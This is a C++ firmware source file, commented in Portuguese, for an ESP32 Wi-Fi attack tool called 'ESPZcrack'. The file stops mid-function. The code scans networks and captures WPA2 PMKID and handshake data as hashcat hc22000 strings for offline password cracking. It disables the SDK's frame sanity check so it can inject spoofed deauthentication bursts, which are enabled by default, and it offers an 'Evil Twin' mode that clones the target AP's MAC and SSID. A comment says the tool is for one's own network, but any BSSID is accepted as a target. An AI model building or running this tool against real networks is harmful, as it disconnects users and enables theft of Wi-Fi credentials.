// ESPZcrack (Rede Wi-Fi): varredura de redes e captura de PMKID no modo monitor (promíscuo) do ESP32. Roda nativo:
// o telefone só escolhe o alvo e guarda o hc22000; a quebra é feita no PC/celular (hashcat). Estudo da própria rede.
//
// Põe o ESP no canal do alvo em modo monitor e escuta os quadros EAPOL. Quando um aparelho se conecta à rede alvo,
// o ponto de acesso manda a mensagem 1 (M1) e o aparelho a mensagem 2 (M2) do 4-way handshake. Dali saem dois
// materiais para o hashcat (formato hc22000):
//   - PMKID (WPA*01): o RSN PMKID KDE que o M1 costuma trazer; depende do roteador mandar.
//   - Handshake (WPA*02): ANonce do M1 + SNonce/MIC/quadro EAPOL do M2; funciona em qualquer reconexão WPA2.
// Pega os dois quando dá. Para o handshake aparecer sem reconectar à mão, a captura também pode DISPARAR DEAUTH
// (opcional, ligado por padrão) nas estações da rede alvo: elas caem e reconectam, e o 4-way handshake passa pelo
// monitor. É injeção de quadros 802.11 crua (ieee80211_raw_frame_sanity_check desligado + esp_wifi_80211_tx), SÓ
// na própria rede — estudo autorizado. Enquanto captura, o ESP sai do Wi-Fi de casa (redePausar) e o Bluetooth é
// desligado (o controle fica pela USB ou a captura segue sozinha).
//
// A VALIDAR NA BANCADA: a leitura dos quadros 802.11 depende do alvo; testar com uma rede do dono e ajustar.
#include <WiFi.h>
#include <esp_wifi.h>

#include <atomic>
#include <string.h>
#include <vector>

#include <mbedtls/base64.h>

#include "sistema.h"

// O SDK do ESP32 tem uma checagem interna (símbolo fraco) que recusa quadros 802.11 com endereço de origem forjado,
// barrando a injeção de deauth. Definir a nossa versão (símbolo forte) faz o linker usar esta, que libera o envio
// cru. Técnica pública; escrita do zero (MIT). Só é consultada quando NÓS chamamos esp_wifi_80211_tx (na captura).
extern "C" int ieee80211_raw_frame_sanity_check(int32_t, int32_t, int32_t) { return 0; }

// ---------------------------------------------------------------- estado

enum class Fase : uint8_t { OCIOSO, VARRENDO, CAPTURANDO };
static portMUX_TYPE crackMux = portMUX_INITIALIZER_UNLOCKED;
static std::atomic<Fase> fase{Fase::OCIOSO};

// Alvo da captura
static uint8_t alvoBssid[6];
static char alvoSsid[CRACK_ESSID_MAX + 1];
static int alvoCanal = 0;

// Resultado da captura (escrito na tarefa do Wi-Fi, lido no loop)
static std::atomic<bool> achouPmkid{false};
static uint8_t pmkid[16];
static uint8_t staMac[6];
// Handshake completo (WPA*02): ANonce vem do M1, o resto (SNonce/MIC/quadro EAPOL) vem do M2.
static std::atomic<bool> achouHandshake{false};
static std::atomic<bool> temM1{false};
static uint8_t hsAnonce[32];   // ANonce do M1
static uint8_t hsStaM1[6];     // estação do M1 (o M2 tem que bater)
static uint8_t hsMic[16];      // MIC do M2
static uint8_t hsSta[6];       // estação do M2
static uint8_t hsEapol[256];   // quadro EAPOL do M2 com o MIC zerado
static int hsEapolLen = 0;
static std::atomic<uint32_t> pmkidEm{0};   // quando achou o PMKID (dá uma folga esperando o M2)
static std::atomic<uint32_t> pacotes{0};   // todos os quadros de dados do canal (qualquer rede)
static std::atomic<uint32_t> doAlvo{0};    // só os da rede alvo (passaram no filtro de BSSID)
static std::atomic<uint32_t> eapols{0};
static uint32_t capturaDesde = 0;
static uint32_t capturaDuracaoS = 0;
static uint32_t ultimoProgresso = 0;
static uint32_t ligarEm = 0;  // quando ligar o monitor (0 = já ligado); dá tempo do "ok" chegar antes do BT cair

// Método da captura: monitor puro (padrão) ou Evil Twin (sobe um SoftAP clonado do alvo). Nos dois a captura é pelo
// monitor; o clone muda só a origem do deauth (interface de AP = BSSID) e cria um gêmeo que empurra a estação a cair.
static bool usarClone = false;
static wifi_interface_t deauthIf = WIFI_IF_STA;

// Deauth: estações do alvo vistas no monitor (deauth dirigido) e quando foi a última rajada.
static bool usarDeauth = true;
static uint8_t estacoes[CRACK_DEAUTH_ESTACOES][6];
static std::atomic<int> nEstacoes{0};
static uint32_t ultimoDeauth = 0;
static std::atomic<uint32_t> deauthEnviados{0};
static std::atomic<uint32_t> ultimoEapol{0};  // quando chegou o último EAPOL (p/ pausar o deauth e não cortar o handshake)

// PCAP: guarda os quadros EAPOL crus vistos (diagnóstico). Escrito só na tarefa do Wi-Fi (callback serializado, um
// único escritor) e lido no fim, com o monitor já desligado — por isso não precisa do crackMux.
static uint8_t pcapQuadros[CRACK_PCAP_QUADROS][CRACK_PCAP_QUADRO_MAX];
static uint16_t pcapLens[CRACK_PCAP_QUADROS];
static uint32_t pcapTs[CRACK_PCAP_QUADROS];
static std::atomic<int> nPcap{0};

bool crackOcupado() { return fase.load(std::memory_order_acquire) != Fase::OCIOSO; }
bool crackCapturando() { return fase.load(std::memory_order_acquire) == Fase::CAPTURANDO; }

// Último resultado, guardado para reenviar quando um app reconecta (a captura segue mesmo com o BLE caído).
static bool temResultado = false;

void iniciarCrack() {}

// ---------------------------------------------------------------- utilidades

static const char *segTexto(wifi_auth_mode_t m) {
  switch (m) {
    case WIFI_AUTH_OPEN: return "aberta";
    case WIFI_AUTH_WEP: return "WEP";
    case WIFI_AUTH_WPA_PSK: return "WPA";
    case WIFI_AUTH_WPA2_PSK: return "WPA2";
    case WIFI_AUTH_WPA_WPA2_PSK: return "WPA/WPA2";
    case WIFI_AUTH_WPA2_ENTERPRISE: return "WPA2-Enterprise";
    case WIFI_AUTH_WPA3_PSK: return "WPA3";
    case WIFI_AUTH_WPA2_WPA3_PSK: return "WPA2/WPA3";
    default: return "?";
  }
}

static void bssidTexto(const uint8_t *b, char *fora) {
  snprintf(fora, 18, "%02X:%02X:%02X:%02X:%02X:%02X", b[0], b[1], b[2], b[3], b[4], b[5]);
}

static bool parseBssid(const char *s, uint8_t *fora) {
  if (!s || strlen(s) != 17) return false;
  for (int i = 0; i < 17; i++) {
    if (i % 3 == 2) {
      if (s[i] != ':') return false;
    } else if (!isxdigit((unsigned char)s[i])) {
      return false;
    }
  }
  int v[6], lido = 0;
  if (sscanf(s, "%2x:%2x:%2x:%2x:%2x:%2x%n", &v[0], &v[1], &v[2], &v[3], &v[4], &v[5], &lido) != 6 || lido != 17) {
    return false;
  }
  for (int i = 0; i < 6; i++) {
    if (v[i] < 0 || v[i] > 255) return false;
    fora[i] = (uint8_t)v[i];
  }
  return true;
}

// ---------------------------------------------------------------- varredura

static void mandarVarredura() {
  int n = WiFi.scanComplete();
  JsonDocument j;
  JsonArray a = j["redes"].to<JsonArray>();
  if (n < 0) {
    j["erro"] = "Falha na varredura; tente de novo";
    WiFi.scanDelete();
    evento("crack", "redes", j);
    return;
  }
  for (int i = 0; i < n && a.size() < 40; i++) {
    const uint8_t *b = WiFi.BSSID(i);
    if (!b) continue;
    JsonObject o = a.add<JsonObject>();
    String s = WiFi.SSID(i);
    o["ssid"] = s;
    o["oculta"] = s.isEmpty();
    char bt[18];
    bssidTexto(b, bt);
    o["bssid"] = bt;
    o["canal"] = WiFi.channel(i);
    o["rssi"] = WiFi.RSSI(i);
    o["seguranca"] = segTexto(WiFi.encryptionType(i));
  }
  WiFi.scanDelete();
  evento("crack", "redes", j);
}

// ---------------------------------------------------------------- modo monitor

// Guarda o MAC de uma estação do alvo (para deauth dirigido). Roda na tarefa do Wi-Fi, sob o crackMux.
static void lembrarEstacao(const uint8_t *sta) {
  portENTER_CRITICAL(&crackMux);
  int n = nEstacoes.load(std::memory_order_relaxed);
  bool achou = false;
  for (int i = 0; i < n; i++)
    if (memcmp(estacoes[i], sta, 6) == 0) { achou = true; break; }
  if (!achou && n < CRACK_DEAUTH_ESTACOES) {
    memcpy(estacoes[n], sta, 6);
    nEstacoes.store(n + 1, std::memory_order_relaxed);
  }
  portEXIT_CRITICAL(&crackMux);
}

// Roda na tarefa do Wi-Fi: só olha o quadro, extrai o material e marca. Nada de registrar()/alocar aqui.
// Campos do EAPOL-Key (a partir de `key`): descType(1) keyInfo(2) keyLen(2) replay(8) nonce(32) iv(16) rsc(8)
// id(8) mic(16) keyDataLen(2) keyData(...). Logo: nonce em key+13, MIC em key+77, keyDataLen em key+93.
static void aoReceber(void *buf, wifi_promiscuous_pkt_type_t tipo) {
  if (fase.load(std::memory_order_acquire) != Fase::CAPTURANDO ||
      achouHandshake.load(std::memory_order_acquire) ||
      tipo != WIFI_PKT_DATA) return;
  const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *p = pkt->payload;
  int len = pkt->rx_ctrl.sig_len;
  if (len < 24) return;
  pacotes.fetch_add(1, std::memory_order_relaxed);

  // Cabeçalho 802.11: frame control (2) + duration (2) + addr1 (6) + addr2 (6) + addr3 (6) + seq (2) = 24; QoS +2
  bool toDS = p[1] & 0x01;
  bool fromDS = p[1] & 0x02;
  if (toDS && fromDS) return;  // descarta quadros WDS de 4 endereços (cabeçalho maior)
  bool qos = (p[0] & 0x8C) == 0x88;  // subtipo QoS Data
  int hdr = 24 + (qos ? 2 : 0);

  const uint8_t *a1 = p + 4, *a2 = p + 10, *a3 = p + 16;
  const uint8_t *bssid, *sta;
  if (fromDS && !toDS) { bssid = a2; sta = a1; }       // AP -> estação (M1 e M3 vêm assim)
  else if (!fromDS && toDS) { bssid = a1; sta = a2; }  // estação -> AP (M2 e M4 vêm assim)
  else { bssid = a3; sta = a1; }
  if (memcmp(bssid, alvoBssid, 6) != 0) return;        // não é da rede alvo
  doAlvo.fetch_add(1, std::memory_order_relaxed);
  // Lembra a estação (unicast) do alvo para mirar o deauth; broadcast/multicast (bit 0 do 1º octeto) não serve.
  if (usarDeauth && !(sta[0] & 0x01)) lembrarEstacao(sta);

  // LLC/SNAP do EAPOL: AA AA 03 00 00 00 88 8E
  static const uint8_t snap[] = {0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8E};
  if (len < hdr + 8 || memcmp(p + hdr, snap, 8) != 0) return;
  eapols.fetch_add(1, std::memory_order_relaxed);
  ultimoEapol.store(millis(), std::memory_order_relaxed);  // handshake em andamento: a rajada de deauth segura um pouco
  // Guarda o quadro EAPOL cru para o .pcap (até CRACK_PCAP_QUADROS). Único escritor (callback do Wi-Fi), sem lock.
  {
    int np = nPcap.load(std::memory_order_relaxed);
    if (np < CRACK_PCAP_QUADROS) {
      int cl = len > CRACK_PCAP_QUADRO_MAX ? CRACK_PCAP_QUADRO_MAX : len;
      memcpy(pcapQuadros[np], p, cl);
      pcapLens[np] = (uint16_t)cl;
      pcapTs[np] = millis();
      nPcap.store(np + 1, std::memory_order_release);
    }
  }

  const uint8_t *eapol = p + hdr + 8;             // version(1) type(1) length(2)
  if (len < (int)(eapol - p) + 4 || eapol[1] != 3) return;  // type 3 = EAPOL-Key
  const uint8_t *key = eapol + 4;
  if (len < (int)(key - p) + 95) return;          // precisa até o keyDataLen (key+93..94)
  uint16_t keyInfo = (key[1] << 8) | key[2];
  bool kMic = keyInfo & 0x0100;     // MIC presente
  bool kAck = keyInfo & 0x0080;     // Key ACK
  bool kSecure = keyInfo & 0x0200;  // Secure
  const uint8_t *nonce = key + 13;

  // M1 (AP -> estação, ACK sem MIC): guarda o ANonce e procura o PMKID no key data.
  if (kAck && !kMic) {
    portENTER_CRITICAL(&crackMux);
    memcpy(hsAnonce, nonce, 32);
    memcpy(hsStaM1, sta, 6);
    temM1.store(true, std::memory_order_release);
    if (!achouPmkid.load(std::memory_order_acquire)) {
      int kdl = (key[93] << 8) | key[94];
      const uint8_t *kd = key + 95;
      if (len >= (int)(kd - p) + kdl) {
        for (int i = 0; i + 22 <= kdl;) {
          if (kd[i] == 0xDD && kd[i + 1] >= 0x14 &&
              kd[i + 2] == 0x00 && kd[i + 3] == 0x0F && kd[i + 4] == 0xAC && kd[i + 5] == 0x04) {
            // Vários roteadores mandam o KDE com o PMKID ZERADO (sem cache PMKSA): não quebra, então ignora.
            bool zero = true;
            for (int z = 0; z < 16; z++)
              if (kd[i + 6 + z]) { zero = false; break; }
            if (!zero) {
              memcpy(pmkid, kd + i + 6, 16);
              memcpy(staMac, sta, 6);
              pmkidEm.store(millis(), std::memory_order_release);
              achouPmkid.store(true, std::memory_order_release);
            }
            break;
          }
          if (kd[i] == 0xDD) i += 2 + kd[i + 1];
          else i++;
        }
      }
    }
    portEXIT_CRITICAL(&crackMux);
    return;
  }

  // M2 (estação -> AP, MIC sem ACK e sem Secure): com o ANonce do M1, monta o handshake completo (WPA*02).
  if (kMic && !kAck && !kSecure) {
    int eapolLen = 4 + ((eapol[2] << 8) | eapol[3]);  // 1x header (4) + corpo EAPOL-Key (mínimo 95)
    if (eapolLen < 99 || eapolLen > (int)sizeof hsEapol) return;
    if (len < (int)(eapol - p) + eapolLen) return;
    portENTER_CRITICAL(&crackMux);
    if (temM1.load(std::memory_order_acquire) && memcmp(sta, hsStaM1, 6) == 0 &&
        !achouHandshake.load(std::memory_order_acquire)) {
      memcpy(hsEapol, eapol, eapolLen);
      memset(hsEapol + 81, 0, 16);  // o MIC (offset 4+77) vai zerado no quadro, como o hashcat exige
      hsEapolLen = eapolLen;
      memcpy(hsMic, key + 77, 16);
      memcpy(hsSta, sta, 6);
      achouHandshake.store(true, std::memory_order_release);
    }
    portEXIT_CRITICAL(&crackMux);
  }
}

// Liga o modo promíscuo (monitor) no canal, filtrando só quadros de dados (onde vêm os EAPOL). Comum aos dois métodos.
static esp_err_t ligarPromiscuo(int canal) {
  esp_err_t err = esp_wifi_set_promiscuous(false);
  if (err == ESP_OK) {
    wifi_promiscuous_filter_t filtro = {};
    filtro.filter_mask = WIFI_PROMIS_FILTER_MASK_DATA;
    err = esp_wifi_set_promiscuous_filter(&filtro);
  }
  if (err == ESP_OK) err = esp_wifi_set_promiscuous_rx_cb(&aoReceber);
  if (err == ESP_OK) err = esp_wifi_set_promiscuous(true);
  if (err == ESP_OK) err = esp_wifi_set_channel(canal, WIFI_SECOND_CHAN_NONE);
  return err;
}

static bool monitorLigar(int canal) {
  // Com Wi-Fi e Bluetooth ligados juntos, o SDK EXIGE o modem sleep (antena única) e o RX fica quase morto (~1 pkt/s):
  // não dá para pegar o handshake. Então DESLIGAMOS o Bluetooth na captura (blePausar) e aí o Wi-Fi pode ficar em RX
  // contínuo (WIFI_PS_NONE). O controle cai, mas a captura é resiliente: segue sozinha e guarda o resultado; o BT volta
  // em monitorDesligar e o app reconecta. Desassocia SEM desligar o rádio (disconnect(true,...) pararia o esp_wifi).
  blePausar();
  WiFi.disconnect(false, false);
  deauthIf = WIFI_IF_STA;  // sem clone, o deauth sai pela interface STA (addr2 forjado = BSSID no próprio quadro)
  esp_err_t err = esp_wifi_set_ps(WIFI_PS_NONE);
  if (err == ESP_OK) err = ligarPromiscuo(canal);
  if (err != ESP_OK) {
    registrar("ESPZcrack: falha ao ligar monitor (0x%x)", (unsigned)err);
    return false;
  }
  return true;
}

static void monitorDesligar() {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  esp_wifi_set_ps(WIFI_PS_MIN_MODEM);  // volta o modem sleep antes de religar o BT
  bleRetomar();
}

// Evil Twin: sobe um SoftAP CLONADO do alvo (mesmo MAC/SSID/canal, WPA2 com senha fictícia) e captura pelo monitor
// ao mesmo tempo. O gêmeo + as rajadas de deauth (agora pela interface de AP, origem = BSSID real) fazem a estação
// cair e reassociar na rede REAL; o handshake WPA*02 passa pelo monitor como sempre. Capturamos o handshake da rede
// real (não do clone), então não há problema de self-TX. **NÃO vence PMF/802.11w** (o deauth continua ignorado).
static bool cloneLigar(int canal) {
  blePausar();
  esp_wifi_set_promiscuous(false);
  esp_wifi_stop();  // precisa parar para trocar o MAC do AP
  esp_err_t err = esp_wifi_set_mode(WIFI_MODE_AP);
  if (err == ESP_OK) err = esp_wifi_set_mac(WIFI_IF_AP, alvoBssid);  // clona o MAC do alvo
  if (err == ESP_OK) {
    wifi_config_t ap = {};
    size_t n = strlen(alvoSsid);
    memcpy(ap.ap.ssid, alvoSsid, n);
    ap.ap.ssid_len = n;
    ap.ap.channel = canal;
    ap.ap.authmode = WIFI_AUTH_WPA2_PSK;  // clona uma rede WPA2 (senha fictícia; não queremos que associem de fato)
    strlcpy((char *)ap.ap.password, "espzclone", sizeof ap.ap.password);
    ap.ap.max_connection = 4;
    ap.ap.beacon_interval = 100;
    err = esp_wifi_set_config(WIFI_IF_AP, &ap);
  }
  if (err == ESP_OK) err = esp_wifi_start();
  if (err == ESP_OK) err = esp_wifi_set_ps(WIFI_PS_NONE);
  deauthIf = WIFI_IF_AP;  // o deauth sai pela interface de AP, cuja MAC é o próprio BSSID clonado
  if (err == ESP_OK) err = ligarPromiscuo(canal);
  if (err != ESP_OK) {
    registrar("ESPZcrack: falha ao subir o clone (0x%x)", (unsigned)err);
    return false;
  }
  return true;
}

static void cloneDesligar() {
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  esp_wifi_stop();
  esp_wifi_set_mode(WIFI_MODE_STA);  // volta a cliente para a rede de casa reconectar (a MAC da STA não foi tocada)
  esp_wifi_start();
  esp_wifi_set_ps(WIFI_PS_MIN_MODEM);
  bleRetomar();
}

// ---------------------------------------------------------------- deauth

// Monta e injeta um quadro de deauth (gerência, subtipo 0xC0): o AP (origem) manda a estação de destino sair.
// Quadro = cabeçalho 802.11 (24) + motivo (2). addr1 destino, addr2/addr3 = BSSID do alvo. Roda na tarefa do loop.
static void enviarDeauth(const uint8_t *destino, uint16_t motivo) {
  uint8_t q[26];
  q[0] = 0xC0; q[1] = 0x00;          // frame control: gerência, subtipo deauth
  q[2] = 0x00; q[3] = 0x00;          // duração
  memcpy(q + 4, destino, 6);         // addr1: estação (ou broadcast)
  memcpy(q + 10, alvoBssid, 6);      // addr2: origem = AP
  memcpy(q + 16, alvoBssid, 6);      // addr3: BSSID
  q[22] = 0x00; q[23] = 0x00;        // sequência (o rádio preenche)
  q[24] = motivo & 0xFF;             // motivo (little-endian)
  q[25] = (motivo >> 8) & 0xFF;
  if (esp_wifi_80211_tx(deauthIf, q, sizeof q, false) == ESP_OK)
    deauthEnviados.fetch_add(1, std::memory_order_relaxed);
}

// Uma rajada: broadcast (pega estações ociosas) + dirigido a cada estação vista do alvo. Motivo 0x07 (Class-3 frame
// from nonassociated STA), o que os roteadores usam para expulsar. Não derruba a captura — o monitor segue ouvindo.
static void mandarDeauthRajada() {
  static const uint8_t BROADCAST[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
  uint8_t locais[CRACK_DEAUTH_ESTACOES][6];
  int n;
  portENTER_CRITICAL(&crackMux);
  n = nEstacoes.load(std::memory_order_relaxed);
  if (n) memcpy(locais, estacoes, (size_t)n * 6);
  portEXIT_CRITICAL(&crackMux);
  for (int r = 0; r < CRACK_DEAUTH_RAJADA; r++) {
    enviarDeauth(BROADCAST, 0x0007);
    for (int i = 0; i < n; i++) enviarDeauth(locais[i], 0x0007);
  }
}

// ---------------------------------------------------------------- captura

static void progresso() {
  JsonDocument j;
  j["pacotes"] = pacotes.load(std::memory_order_relaxed);
  j["doAlvo"] = doAlvo.load(std::memory_order_relaxed);
  j["eapol"] = eapols.load(std::memory_order_relaxed);
  j["deauth"] = deauthEnviados.load(std::memory_order_relaxed);
  j["estacoes"] = nEstacoes.load(std::memory_order_relaxed);
  j["segundos"] = (millis() - capturaDesde) / 1000;
  j["rodando"] = true;
  evento("crack", "progresso", j);
}

static void terminar() {
  bool radioAtivo = (fase.load(std::memory_order_acquire) == Fase::CAPTURANDO && ligarEm == 0);
  ligarEm = 0;
  fase.store(Fase::OCIOSO, std::memory_order_release);
  if (radioAtivo) { if (usarClone) cloneDesligar(); else monitorDesligar(); }
  redePausar(false);  // a rede volta a cuidar do Wi-Fi de casa
}

// ---------------------------------------------------------------- pcap

static void put32(std::vector<uint8_t> &v, uint32_t x) {
  v.push_back(x & 0xFF); v.push_back((x >> 8) & 0xFF); v.push_back((x >> 16) & 0xFF); v.push_back((x >> 24) & 0xFF);
}
static void put16(std::vector<uint8_t> &v, uint16_t x) { v.push_back(x & 0xFF); v.push_back((x >> 8) & 0xFF); }

// Serializa os quadros EAPOL guardados num .pcap (LINKTYPE_IEEE802_11 = 105) em base64, para abrir no Wireshark.
// Lido no fim da captura (monitor desligado), sem lock. Devolve false se não houver quadro.
static bool montarPcap(String &fora) {
  int n = nPcap.load(std::memory_order_acquire);
  if (n <= 0) return false;
  std::vector<uint8_t> v;
  v.reserve(24 + (size_t)n * (16 + 160));
  put32(v, 0xA1B2C3D4); put16(v, 2); put16(v, 4);             // magic, versão 2.4
  put32(v, 0); put32(v, 0); put32(v, 65535); put32(v, 105);  // thiszone, sigfigs, snaplen, network = 802.11
  for (int i = 0; i < n; i++) {
    uint32_t dt = pcapTs[i] - capturaDesde;                   // tempo relativo ao início do monitor
    put32(v, dt / 1000);
    put32(v, (dt % 1000) * 1000);
    put32(v, pcapLens[i]);
    put32(v, pcapLens[i]);
    v.insert(v.end(), pcapQuadros[i], pcapQuadros[i] + pcapLens[i]);
  }
  size_t olen = 0;
  mbedtls_base64_encode(nullptr, 0, &olen, v.data(), v.size());  // mede
  std::vector<uint8_t> out(olen + 1);
  if (mbedtls_base64_encode(out.data(), out.size(), &olen, v.data(), v.size()) != 0) return false;
  fora = String((const char *)out.data(), olen);
  return true;
}

// Monta os dados do resultado a partir do estado atual (que persiste depois de terminar a captura). Usado tanto no
// fim da captura quanto para reenviar a quem reconecta.
static void montarResultado(JsonDocument &j) {
  portENTER_CRITICAL(&crackMux);
  bool pm = achouPmkid.load(std::memory_order_acquire);
  bool hs = achouHandshake.load(std::memory_order_acquire);
  uint8_t pmLocal[16], staLocal[6], micLocal[16], hsStaLocal[6], anonceLocal[32], eapolLocal[256];
  int eapolLenLocal = hsEapolLen;
  if (pm) {
    memcpy(pmLocal, pmkid, sizeof pmLocal);
    memcpy(staLocal, staMac, sizeof staLocal);
  }
  if (hs) {
    memcpy(micLocal, hsMic, sizeof micLocal);
    memcpy(hsStaLocal, hsSta, sizeof hsStaLocal);
    memcpy(anonceLocal, hsAnonce, sizeof anonceLocal);
    memcpy(eapolLocal, hsEapol, eapolLenLocal);
  }
  portEXIT_CRITICAL(&crackMux);

  bool algo = pm || hs;
  j["capturou"] = algo;
  if (algo) {
    char ah[13], eh[CRACK_ESSID_MAX * 2 + 1];
    bytesParaHex(alvoBssid, 6, ah);
    bytesParaHex((const uint8_t *)alvoSsid, strlen(alvoSsid), eh);
    String hc;
    if (pm) {
      // hashcat 22000, categoria 01 (PMKID): WPA*01*<pmkid>*<ap>*<sta>*<essid>***
      char ph[33], sh[13];
      bytesParaHex(pmLocal, 16, ph);
      bytesParaHex(staLocal, 6, sh);
      hc = String("WPA*01*") + ph + "*" + ah + "*" + sh + "*" + eh + "***";
    }
    if (hs) {
      // categoria 02 (handshake): WPA*02*<mic>*<ap>*<sta>*<essid>*<anonce>*<eapol M2 c/ MIC zerado>*00
      char mh[33], sh[13], anh[65], eph[sizeof hsEapol * 2 + 1];
      bytesParaHex(micLocal, 16, mh);
      bytesParaHex(hsStaLocal, 6, sh);
      bytesParaHex(anonceLocal, 32, anh);
      bytesParaHex(eapolLocal, eapolLenLocal, eph);
      if (hc.length()) hc += "\n";
      hc += String("WPA*02*") + mh + "*" + ah + "*" + sh + "*" + eh + "*" + anh + "*" + eph + "*00";
    }
    j["tipo"] = (pm && hs) ? "pmkid+handshake" : (hs ? "handshake" : "pmkid");
    j["hc22000"] = hc;
    j["rede"] = alvoSsid;
  }
  j["segundos"] = capturaDuracaoS;
  j["pacotes"] = pacotes.load(std::memory_order_relaxed);
  j["doAlvo"] = doAlvo.load(std::memory_order_relaxed);
  j["eapol"] = eapols.load(std::memory_order_relaxed);
  // .pcap dos quadros EAPOL vistos (diagnóstico no Wireshark), mesmo quando não fechou o handshake.
  String pc;
  if (montarPcap(pc)) j["pcap"] = pc;
}

static void resultado() {
  // Desliga o promíscuo antes de ler os buffers compartilhados com aoReceber().
  esp_wifi_set_promiscuous(false);
  esp_wifi_set_promiscuous_rx_cb(nullptr);
  capturaDuracaoS = (millis() - capturaDesde) / 1000;
  JsonDocument j;
  montarResultado(j);
  evento("crack", "resultado", j);
  bool pm = achouPmkid.load(std::memory_order_acquire);
  bool hs = achouHandshake.load(std::memory_order_acquire);
  const char *resTxt = (pm && hs) ? "PMKID + handshake capturados"
                     : hs         ? "handshake capturado"
                     : pm         ? "PMKID capturado"
                                  : "nada capturado";
  registrar("ESPZcrack: %s (%lu pacotes, %lu do alvo, %lu EAPOL, %lu deauth)", resTxt,
            (unsigned long)pacotes.load(std::memory_order_relaxed),
            (unsigned long)doAlvo.load(std::memory_order_relaxed),
            (unsigned long)eapols.load(std::memory_order_relaxed),
            (unsigned long)deauthEnviados.load(std::memory_order_relaxed));
  temResultado = true;  // reenvia a quem reconectar (o BLE pode ter caído durante a captura)
  terminar();
}

// Chamado quando um canal entra: se a captura terminou enquanto ninguém olhava, reentrega o resultado só para ele.
void crackReenviar(uint32_t canal) {
  if (!temResultado) return;
  JsonDocument j;
  montarResultado(j);
  eventoCanal(canal, "crack", "resultado", j);
}

// Ninguém conectado: nada de captura rodando sem alguém olhando.
void pararCrack() {
  Fase f = fase.load(std::memory_order_acquire);
  if (f == Fase::OCIOSO) return;
  if (f == Fase::VARRENDO) WiFi.scanDelete();
  else registrar("ESPZcrack interrompido");
  terminar();
}

// ---------------------------------------------------------------- chamadas

bool chamarCrack(const char *fn, Args a, JsonVariant valor, String &erro) {
  if (!strcmp(fn, "scan")) {
    if (fase.load(std::memory_order_acquire) != Fase::OCIOSO) return erro = "O ESPZcrack já está em uso", false;
    redePausar(true);
    fase.store(Fase::VARRENDO, std::memory_order_release);
    if (WiFi.scanNetworks(true, true) != WIFI_SCAN_RUNNING) {
      fase.store(Fase::OCIOSO, std::memory_order_release);
      redePausar(false);
      return erro = "A varredura não começou; tente de novo", false;
    }
    valor["ok"] = true;
    return true;
  }
  if (!strcmp(fn, "capturar")) {
    if (fase.load(std::memory_order_acquire) != Fase::OCIOSO) return erro = "O ESPZcrack já está em uso", false;
    const char *ssid = a[0] | "";
    const char *bssid = a[1] | "";
    int canal = a[2] | 0;
    if (!ssid[0] || strlen(ssid) > CRACK_ESSID_MAX) return erro = "Rede inválida", false;
    if (!parseBssid(bssid, alvoBssid)) return erro = "BSSID inválido", false;
    if (canal < 1 || canal > 14) return erro = "Canal inválido", false;
    strlcpy(alvoSsid, ssid, sizeof alvoSsid);
    alvoCanal = canal;
    usarDeauth = a[3] | true;  // deauth liga por padrão; o app pode mandar false para captura passiva
    usarClone = !strcmp(a[4] | "monitor", "clone");  // método: "monitor" (padrão) ou "clone" (Evil Twin)
    if (usarClone) usarDeauth = true;  // o Evil Twin depende do deauth para empurrar a estação
    portENTER_CRITICAL(&crackMux);
    achouPmkid.store(false, std::memory_order_release);
    achouHandshake.store(false, std::memory_order_release);
    temM1.store(false, std::memory_order_release);
    hsEapolLen = 0;
    pmkidEm.store(0, std::memory_order_release);
    nEstacoes.store(0, std::memory_order_release);
    portEXIT_CRITICAL(&crackMux);
    ultimoDeauth = 0;
    deauthEnviados.store(0, std::memory_order_relaxed);
    ultimoEapol.store(0, std::memory_order_relaxed);
    nPcap.store(0, std::memory_order_relaxed);
    temResultado = false;
    pacotes.store(0, std::memory_order_relaxed);
    doAlvo.store(0, std::memory_order_relaxed);
    eapols.store(0, std::memory_order_relaxed);
    capturaDuracaoS = 0;
    capturaDesde = ultimoProgresso = millis();
    redePausar(true);
    // NÃO liga o monitor agora: ligar desliga o Bluetooth (RX contínuo). Primeiro deixa o "ok" e o aviso chegarem ao
    // app; o monitor liga no próximo cuidarCrack, depois de ligarEm. Aí o BT cai e a captura segue sozinha.
    ligarEm = millis() + 1500;
    fase.store(Fase::CAPTURANDO, std::memory_order_release);
    registrar("ESPZcrack: alvo %s (canal %d)%s%s; o Bluetooth vai cair para capturar", ssid, canal,
              usarClone ? " via Evil Twin" : "", usarDeauth && !usarClone ? " com deauth" : "");
    {
      JsonDocument j;
      j["ssid"] = alvoSsid;
      j["canal"] = alvoCanal;
      j["segundos"] = CRACK_CAPTURA_MAX_S;
      j["deauth"] = usarDeauth;
      j["metodo"] = usarClone ? "clone" : "monitor";
      evento("crack", "capturando", j);
    }
    valor["ok"] = true;
    return true;
  }
  if (!strcmp(fn, "parar")) {
    Fase f = fase.load(std::memory_order_acquire);
    if (f == Fase::OCIOSO) return erro = "Nada para parar", false;
    if (f == Fase::VARRENDO) WiFi.scanDelete();
    registrar("ESPZcrack parado");
    terminar();
    valor["ok"] = true;
    return true;
  }
  return erro = String("crack.") + fn + " não existe", false;
}

// ---------------------------------------------------------------- laço

void cuidarCrack() {
  Fase f = fase.load(std::memory_order_acquire);
  if (f == Fase::VARRENDO) {
    if (WiFi.scanComplete() == WIFI_SCAN_RUNNING) return;
    mandarVarredura();
    fase.store(Fase::OCIOSO, std::memory_order_release);
    redePausar(false);
  } else if (f == Fase::CAPTURANDO) {
    if (ligarEm) {  // hora de ligar o rádio (desliga o BT e começa o RX contínuo), já com o "ok" entregue
      if ((int32_t)(millis() - ligarEm) < 0) return;
      ligarEm = 0;
      if (!(usarClone ? cloneLigar(alvoCanal) : monitorLigar(alvoCanal))) {
        terminar();
        return;
      }
      capturaDesde = ultimoProgresso = millis();  // conta o tempo a partir daqui
      return;
    }
    if (achouHandshake.load(std::memory_order_acquire)) return resultado();  // handshake completo (já pega o PMKID junto, se veio no M1)
    // Pegou o PMKID mas o M2 não veio em 4 s: entrega só o PMKID (não segura os 60 s à toa).
    if (achouPmkid.load(std::memory_order_acquire)) {
      uint32_t pEm = pmkidEm.load(std::memory_order_acquire);
      if (pEm && millis() - pEm > 4000) return resultado();
    }
